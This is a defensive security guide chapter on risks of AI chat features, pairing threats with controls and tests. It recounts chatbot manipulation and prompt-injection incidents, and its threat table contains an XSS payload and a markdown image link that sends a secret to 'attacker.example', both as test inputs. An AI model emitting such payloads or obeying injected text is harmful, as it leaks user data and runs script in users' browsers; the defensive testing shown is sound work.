# AI chat

A chat box sends user text to a model and shows the model's text back, often with your documents, your tools and your other users' data somewhere in between. Everything the model reads can steer it, and everything it writes is untrusted output.

## What goes wrong

- **The bot makes promises for you.** In December 2023 a user of a Chevrolet dealership's website chatbot (Chevrolet of Watsonville) got it to "agree" to sell a 2024 Tahoe for $1 by telling it to agree with anything the customer said and to call each answer a legally binding offer; screenshots spread widely, the offer was not honoured, and the bot was taken offline. In February 2024 a Canadian tribunal, British Columbia's Civil Resolution Tribunal, held Air Canada liable for its website chatbot's wrong answer about bereavement fares and ordered it to pay the difference (Moffatt v. Air Canada, 2024 BCCRT 149). Your bot speaks for you.
- **One user sees another user's chats.** In March 2023 a bug in an open-source Redis client library let some ChatGPT users see the titles of other users' conversations, and exposed payment-related information of 1.2% of ChatGPT Plus subscribers who were active during a nine-hour window (OpenAI's incident post, March 24, 2023). Caching and session mix-ups matter as much as prompts.
- **Employees paste secrets in.** In May 2023 Samsung banned generative AI tools on company devices and networks after staff uploaded internal source code to ChatGPT, as reported by Bloomberg and others. Whatever goes into the prompt goes to the provider under its retention terms.
- **Prompt injection through content.** The model can't tell your instructions from text inside a document, web page or email it was asked to read. OWASP ranks prompt injection first in its Top 10 for LLM Applications 2025. Once the model can call tools or render links and images, injected text can exfiltrate data (see [chapter 23](../23-ai-agents-and-mcp.md)).
- **Bill shock.** A chat endpoint without per-user limits and a global budget is an open tab: one script can spend your monthly budget in an afternoon. OWASP lists this as unbounded consumption.

## Threat, control, test

| Threat | Control | Test |
|---|---|---|
| Runaway spend | Reserve budget atomically before each call; fail closed at a daily cap | Existing: `examples/worker/test/app.test.ts`: *reserves budget atomically and fails closed at the cap*; *does not overspend under concurrent reservations* |
| Spend spike nobody notices | Alert once when the cap refuses calls | Existing: `examples/worker/test/observability.test.ts`: *a refusal at the cost cap raises one alert, then counts the rest* |
| One user consumes the whole budget | Per-user rate limit and per-user daily token budget | Existing (limiter): `examples/worker/test/app.test.ts`: *rate limit windows reset*. Write this test: user A's 51st message in a day returns 429 while user B still gets answers |
| Retrieval returns another tenant's documents | Filter retrieval by tenant in the database (RLS on chunks and embeddings), not in the prompt | Existing (pattern): `examples/supabase/supabase/tests/security.test.sql` (pgTAP): *tenant A cannot read tenant B documents*. Write this test: with two tenants holding near-identical chunks, a similarity search as tenant A returns zero rows from tenant B |
| Chat history leaks across users | Conversations keyed by user and tenant, read under RLS; no shared caches keyed by prompt text | Write this test: user B requesting user A's conversation ID gets 404, and the cache key includes the user ID |
| Model output runs as code in the browser (XSS through markdown or HTML) | Render output as text or sanitised markdown; CSP without `unsafe-inline` | Existing (CSP): `examples/vercel/test/vercel.test.ts`: *pins connect-src to one database host and uses a nonce*. Write this test: a model reply containing `<img src=x onerror=alert(1)>` renders as text, with no `img` element in the DOM |
| Injected text exfiltrates data through links or images | Don't auto-load images from model output; allowlist link hosts; `connect-src` pinned | Write this test: a reply containing `![x](https://attacker.example/?q=secret)` produces no request to `attacker.example` (CSP blocks it and the renderer drops it) |
| Model triggers irreversible actions | Tools are read-only by default; writes need a human click; tool scopes are the user's, never the server's | Write this test: a tool call to `delete_record` from the model returns "needs approval" and changes nothing until an approval request from the user's session |
| The bot commits you to prices, refunds or policy | System prompt is not a control: the bot can't issue discounts or refunds; policy answers link to the written policy | Write this test: a conversation asking for a refund calls no refund tool and the reply contains the policy link |
| Secrets or personal data in prompts and logs | No secrets in prompts; redact logs; check provider retention and training terms | Existing: `examples/worker/test/observability.test.ts`: *drops sensitive fields whole, at any depth, and keeps the rest*; *scrubs emails, IPs, bearer tokens, JWTs and known key formats from strings* |
| Huge input to burn tokens or time out | Cap message length and conversation length before calling the model | Existing (pattern): `examples/worker/test/app.test.ts`: *rejects oversized bodies before parsing*. Write this test: a 50 KB message returns 413 and no budget is reserved |
| "The AI did it" with no trail | Audit tool calls and approvals: who, what, when, prompt version | Write this test: each approved tool call adds one audit row with the approving user |

## Minimal secure implementation

### Cloudflare Workers + D1

```ts
// POST /api/chat   (session + CSRF)
const body = await readBody(req);                                        // size-capped
const msg = String(body.message ?? "").slice(0, 4000);
const perUser = await rateLimit(env.DB, `chat:${session.userId}`, 50, 86_400);
if (!perUser.allowed) return json({ error: "rate_limited" }, 429);
if (!(await reserveBudgetOrAlert(env, Number(env.AI_DAILY_CAP_USD ?? "5"), 0.01, "chat"))) return json({ error: "busy" }, 503);
const context = await env.DB.prepare("SELECT text FROM chunks WHERE tenant_id = ?1 AND ... LIMIT 5").bind(session.tenantId).all();
const reply = await callModel(system, context, msg);                     // no tools that write
return json({ reply });                                                  // the client renders it as text
```

`reserveBudgetOrAlert` is in [`cost-cap.ts`](../../examples/worker/src/cost-cap.ts) and `rateLimit` in [`rate-limit.ts`](../../examples/worker/src/rate-limit.ts). The retrieval query is a sketch; with Vectorize, pass the tenant as a metadata filter and check it again on the rows you load.

### Supabase + Next.js

- `chunks`, `embeddings` and `conversations` carry `tenant_id` and `user_id`, with forced RLS; the similarity search is a `SECURITY INVOKER` function so RLS applies to it.
- The chat Route Handler runs with the user's session client for retrieval and keeps the model API key server-only (never `NEXT_PUBLIC_`; see *refuses to read server secrets through NEXT_PUBLIC_* in `examples/vercel/test/vercel.test.ts`).
- Render replies with a markdown renderer that disallows raw HTML, and keep the nonce-based CSP from [`security-headers.ts`](../../examples/vercel/lib/security-headers.ts).

More in [chapter 09](../09-ai-features.md) and, for agents and tools, [chapter 23](../23-ai-agents-and-mcp.md).

## Checklist

- [ ] Budget reserved before every call; daily cap; alert on refusal; per-user limits
- [ ] Message and conversation length capped
- [ ] Retrieval and history filtered by tenant and user in the database
- [ ] Output rendered as text or sanitised; no auto-loaded images; CSP pinned
- [ ] Tools read-only by default; writes need a human click
- [ ] The bot can't grant prices, refunds or exceptions
- [ ] No secrets in prompts; logs redacted; provider terms checked
- [ ] Tool calls and approvals audited

---

[← Admin panel](admin-panel.md) · [Feature threats](README.md) · [Data export and deletion →](data-export-and-deletion.md) · [Contents](../../README.md#contents)
